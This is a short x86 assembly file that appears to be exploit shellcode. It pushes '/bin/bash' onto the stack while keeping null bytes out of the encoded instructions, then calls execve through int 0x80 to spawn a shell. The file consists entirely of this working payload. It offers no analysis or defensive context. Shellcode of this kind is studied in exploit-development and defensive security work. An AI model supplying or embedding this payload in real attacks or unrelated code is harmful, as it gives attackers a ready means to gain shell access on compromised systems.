section .text
global _start

_start:
    xor eax, eax

    ; Construct exactly "/bin/bash" without a zero byte in the code
    push byte 0x68
    push "/bas"
    push "/bin"
    mov ebx, esp

    ; argv = {command, NULL}
    push eax
    push ebx
    mov ecx, esp

    ; envp = NULL
    xor edx, edx

    ; execve(command, argv, envp)
    mov al, 0x0b
    int 0x80